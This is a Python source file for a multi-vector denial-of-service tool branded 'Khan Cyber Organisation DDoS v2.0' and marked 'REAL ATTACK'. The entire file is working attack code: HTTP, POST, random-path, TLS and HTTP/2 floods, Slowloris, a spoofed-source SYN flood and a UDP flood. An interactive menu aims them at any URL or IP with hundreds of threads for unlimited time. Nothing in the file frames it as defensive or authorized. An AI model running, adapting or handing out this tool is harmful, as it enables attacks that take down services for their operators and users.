#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
╔══════════════════════════════════════════════════════════════╗
║          KHAN CYBER ORGANISATION - DDoS TOOL v2.0           ║
║                    Author: ARYN ZYQOR                        ║
║            Termux | Linux | Windows | GitHub                 ║
╚══════════════════════════════════════════════════════════════╝
"""

import socket
import threading
import random
import time
import sys
import os
import ssl
import struct
import json
from datetime import datetime

# ─── ANSI Colors ───
class C:
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    MAGENTA = '\033[95m'
    CYAN = '\033[96m'
    WHITE = '\033[97m'
    BOLD = '\033[1m'
    END = '\033[0m'

BANNER = f"""
{C.CYAN}{C.BOLD}
╔══════════════════════════════════════════════════════════════════════╗
║                                                                      ║
║   ██╗  ██╗██╗  ██╗ █████╗ ███╗   ██╗    ██████╗██╗   ██╗██████╗      ║
║   ██║ ██╔╝██║  ██║██╔══██╗████╗  ██║   ██╔════╝╚██╗ ██╔╝██╔══██╗     ║
║   █████╔╝ ███████║███████║██╔██╗ ██║   ██║      ╚████╔╝ ██████╔╝     ║
║   ██╔═██╗ ██╔══██║██╔══██║██║╚██╗██║   ██║       ╚██╔╝  ██╔══██╗     ║
║   ██║  ██╗██║  ██║██║  ██║██║ ╚████║   ╚██████╗   ██║   ██████╔╝     ║
║   ╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═╝╚═╝  ╚═══╝    ╚═════╝   ╚═╝   ╚═════╝      ║
║                                                                      ║
║              KHAN CYBER ORGANISATION  //  DDoS v2.0                  ║
║                    ARYN ZYQOR  //  REAL ATTACK                       ║
╚══════════════════════════════════════════════════════════════════════╝
{C.END}
"""

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Version/17.0 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148",
    "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 Chrome/120.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; rv:109.0) Gecko/20100101 Firefox/119.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:109.0) Gecko/20100101 Firefox/119.0",
    "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:109.0) Gecko/20100101 Firefox/119.0",
]

PATHS = [
    "/", "/index.php", "/index.html", "/login", "/admin",
    "/wp-admin", "/search?q=1", "/?p=1", "/api/v1/",
    "/robots.txt", "/sitemap.xml", "/favicon.ico",
    "/cgi-bin/luci", "/phpmyadmin", "/.env",
    "/static/js/main.js", "/assets/img/logo.png",
    "/user/login", "/admin/login", "/dashboard",
    "/api/health", "/graphql", "/.git/config",
    "/backup.zip", "/config.php", "/db.sql",
]

stats = {"packets": 0, "bytes": 0, "errors": 0, "start": 0}
lock = threading.Lock()

def update_stats(packets=0, bytes_=0, errors=0):
    with lock:
        stats["packets"] += packets
        stats["bytes"] += bytes_
        stats["errors"] += errors

def random_ua():
    return random.choice(USER_AGENTS)

def random_path():
    return random.choice(PATHS)

def resolve_target(target):
    host = target.replace("http://", "").replace("https://", "").split("/")[0]
    try:
        return socket.gethostbyname(host), host
    except socket.gaierror:
        return host, host

# ─── VECTOR 1: HTTP/1.1 FLOOD ───
def http_flood(ip, port, host):
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(4)
            s.connect((ip, port))
            path = random_path()
            ua = random_ua()
            req = (
                f"GET {path} HTTP/1.1\r\n"
                f"Host: {host}\r\n"
                f"User-Agent: {ua}\r\n"
                f"Accept: */*\r\n"
                f"Accept-Language: en-US,en;q=0.9\r\n"
                f"Connection: keep-alive\r\n"
                f"Cache-Control: no-cache\r\n\r\n"
            ).encode()
            s.sendall(req)
            update_stats(packets=1, bytes_=len(req))
            s.close()
        except Exception:
            update_stats(errors=1)

# ─── VECTOR 2: SLOWLORIS ───
def slowloris(ip, port, host, sockets_list):
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(4)
            s.connect((ip, port))
            s.send(f"GET {random_path()} HTTP/1.1\r\n".encode())
            s.send(f"Host: {host}\r\n".encode())
            s.send(f"User-Agent: {random_ua()}\r\n".encode())
            s.send(b"Accept: text/html\r\n")
            s.send(b"Connection: keep-alive\r\n")
            s.send(b"X-a: ")
            sockets_list.append(s)
            update_stats(packets=1)
            while True:
                try:
                    s.send(b"a")
                    update_stats(packets=1)
                    time.sleep(random.uniform(4, 10))
                except Exception:
                    if s in sockets_list:
                        sockets_list.remove(s)
                    s.close()
                    break
        except Exception:
            update_stats(errors=1)
            time.sleep(1)

# ─── VECTOR 3: SYN FLOOD (SCAPY) ───
def syn_flood(ip, port):
    try:
        import scapy.all as scapy
    except ImportError:
        print(f"{C.RED}[!] Scapy install koro: pip install scapy{C.END}")
        return
    while True:
        try:
            src_ip = f"{random.randint(1,254)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"
            src_port = random.randint(1000, 65535)
            seq = random.randint(0, 2**32 - 1)
            pkt = scapy.IP(src=src_ip, dst=ip) / scapy.TCP(sport=src_port, dport=port, flags="S", seq=seq)
            scapy.send(pkt, verbose=False)
            update_stats(packets=1, bytes_=54)
        except Exception:
            update_stats(errors=1)

# ─── VECTOR 4: UDP FLOOD ───
def udp_flood(ip, port):
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            payload = os.urandom(random.randint(1024, 65507))
            s.sendto(payload, (ip, port))
            update_stats(packets=1, bytes_=len(payload))
            s.close()
        except Exception:
            update_stats(errors=1)

# ─── VECTOR 5: TLS HANDSHAKE FLOOD ───
def tls_flood(ip, port, host):
    while True:
        try:
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            s = socket.create_connection((ip, port), timeout=5)
            ss = ctx.wrap_socket(s, server_hostname=host)
            ss.send(b"GET / HTTP/1.1\r\nHost: " + host.encode() + b"\r\n\r\n")
            update_stats(packets=1)
            ss.close()
        except Exception:
            update_stats(errors=1)

# ─── VECTOR 6: HTTP/2 PREFACE FLOOD ───
def http2_flood(ip, port, host):
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(5)
            s.connect((ip, port))
            s.sendall(b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n")
            s.sendall(b"\x00\x00\x00\x04\x00\x00\x00\x00\x00")
            update_stats(packets=2)
            s.close()
        except Exception:
            update_stats(errors=1)

# ─── VECTOR 7: RANDOM PATH FLOOD ───
def random_path_flood(ip, port, host):
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(4)
            s.connect((ip, port))
            path = "/" + "".join(random.choices("abcdef0123456789", k=20))
            req = (
                f"GET {path} HTTP/1.1\r\n"
                f"Host: {host}\r\n"
                f"User-Agent: {random_ua()}\r\n"
                f"Cache-Control: no-cache, no-store\r\n"
                f"Pragma: no-cache\r\n\r\n"
            ).encode()
            s.sendall(req)
            update_stats(packets=1, bytes_=len(req))
            s.close()
        except Exception:
            update_stats(errors=1)

# ─── VECTOR 8: POST FLOOD ───
def post_flood(ip, port, host):
    while True:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(4)
            s.connect((ip, port))
            body = "a" * random.randint(1024, 8192)
            req = (
                f"POST /login HTTP/1.1\r\n"
                f"Host: {host}\r\n"
                f"User-Agent: {random_ua()}\r\n"
                f"Content-Type: application/x-www-form-urlencoded\r\n"
                f"Content-Length: {len(body)}\r\n"
                f"Connection: keep-alive\r\n\r\n"
                f"username=admin&password={body}"
            ).encode()
            s.sendall(req)
            update_stats(packets=1, bytes_=len(req))
            s.close()
        except Exception:
            update_stats(errors=1)

# ─── STATS MONITOR ───
def stats_monitor():
    while True:
        time.sleep(1)
        elapsed = max(time.time() - stats["start"], 1)
        pps = stats["packets"] / elapsed
        mbps = (stats["bytes"] / elapsed) / (1024 * 1024)
        sys.stdout.write(
            f"\r{C.GREEN}[+] Packets: {stats['packets']} | "
            f"PPS: {pps:.1f} | "
            f"Throughput: {mbps:.2f} MB/s | "
            f"Errors: {stats['errors']}{C.END}   "
        )
        sys.stdout.flush()

# ─── ATTACK RUNNER ───
def run_attack(target, port, threads, vector, duration):
    ip, host = resolve_target(target)
    stats["start"] = time.time()

    print(f"\n{C.CYAN}[*] Target: {host} ({ip}):{port}{C.END}")
    print(f"{C.CYAN}[*] Vector: {vector}{C.END}")
    print(f"{C.CYAN}[*] Threads: {threads}{C.END}")
    print(f"{C.CYAN}[*] Duration: {duration}s{C.END}")
    print(f"{C.CYAN}[*] Org: Khan Cyber Organisation | Author: ARYN ZYQOR{C.END}\n")

    stop_time = time.time() + duration if duration > 0 else float("inf")
    threads_list = []
    sockets_list = []

    def worker():
        while time.time() < stop_time:
            if vector == "http":
                http_flood(ip, port, host)
            elif vector == "slowloris":
                slowloris(ip, port, host, sockets_list)
            elif vector == "syn":
                syn_flood(ip, port)
            elif vector == "udp":
                udp_flood(ip, port)
            elif vector == "tls":
                tls_flood(ip, port, host)
            elif vector == "http2":
                http2_flood(ip, port, host)
            elif vector == "random":
                random_path_flood(ip, port, host)
            elif vector == "post":
                post_flood(ip, port, host)
            elif vector == "mix":
                choice = random.choice(["http", "tls", "http2", "random", "post", "slowloris"])
                if choice == "http":
                    http_flood(ip, port, host)
                elif choice == "tls":
                    tls_flood(ip, port, host)
                elif choice == "http2":
                    http2_flood(ip, port, host)
                elif choice == "random":
                    random_path_flood(ip, port, host)
                elif choice == "post":
                    post_flood(ip, port, host)
                elif choice == "slowloris":
                    slowloris(ip, port, host, sockets_list)

    t_stats = threading.Thread(target=stats_monitor, daemon=True)
    t_stats.start()

    for _ in range(threads):
        t = threading.Thread(target=worker, daemon=True)
        t.start()
        threads_list.append(t)

    try:
        while any(t.is_alive() for t in threads_list):
            time.sleep(0.5)
    except KeyboardInterrupt:
        print(f"\n{C.YELLOW}[!] Stopped by user{C.END}")

    for s in sockets_list:
        try:
            s.close()
        except Exception:
            pass

    print(f"\n\n{C.CYAN}[*] Attack complete.{C.END}")
    print(f"{C.GREEN}[+] Total packets: {stats['packets']}{C.END}")
    print(f"{C.GREEN}[+] Total bytes: {stats['bytes']}{C.END}")
    print(f"{C.GREEN}[+] Errors: {stats['errors']}{C.END}")

# ─── MENU ───
def menu():
    os.system("clear")
    print(BANNER)
    print(f"{C.BOLD}Select Attack Vector:{C.END}")
    print(f"  {C.GREEN}1{C.END}. HTTP Flood")
    print(f"  {C.GREEN}2{C.END}. Slowloris")
    print(f"  {C.GREEN}3{C.END}. SYN Flood (Scapy)")
    print(f"  {C.GREEN}4{C.END}. UDP Flood")
    print(f"  {C.GREEN}5{C.END}. TLS/SSL Flood")
    print(f"  {C.GREEN}6{C.END}. HTTP/2 Preface Flood")
    print(f"  {C.GREEN}7{C.END}. Random Path Flood")
    print(f"  {C.GREEN}8{C.END}. POST Flood")
    print(f"  {C.GREEN}9{C.END}. MIX (all combined)")
    print(f"  {C.RED}0{C.END}. Exit")

    try:
        choice = input(f"\n{C.CYAN}[?] Choice: {C.END}").strip()
    except KeyboardInterrupt:
        sys.exit(0)

    if choice == "0":
        sys.exit(0)

    vector_map = {
        "1": "http", "2": "slowloris", "3": "syn",
        "4": "udp", "5": "tls", "6": "http2",
        "7": "random", "8": "post", "9": "mix",
    }
    vector = vector_map.get(choice)
    if not vector:
        print(f"{C.RED}[!] Invalid choice{C.END}")
        return menu()

    target = input(f"{C.CYAN}[?] Target URL or IP: {C.END}").strip()
    if not target:
        print(f"{C.RED}[!] Target required{C.END}")
        return menu()

    port_str = input(f"{C.CYAN}[?] Port (default 80): {C.END}").strip()
    port = int(port_str) if port_str else 80

    threads_str = input(f"{C.CYAN}[?] Threads (default 500): {C.END}").strip()
    threads = int(threads_str) if threads_str else 500

    dur_str = input(f"{C.CYAN}[?] Duration seconds (0=infinite): {C.END}").strip()
    duration = int(dur_str) if dur_str else 0

    run_attack(target, port, threads, vector, duration)
    return menu()

if __name__ == "__main__":
    try:
        menu()
    except KeyboardInterrupt:
        print(f"\n{C.YELLOW}[!] Bye{C.END}")
        sys.exit(0)
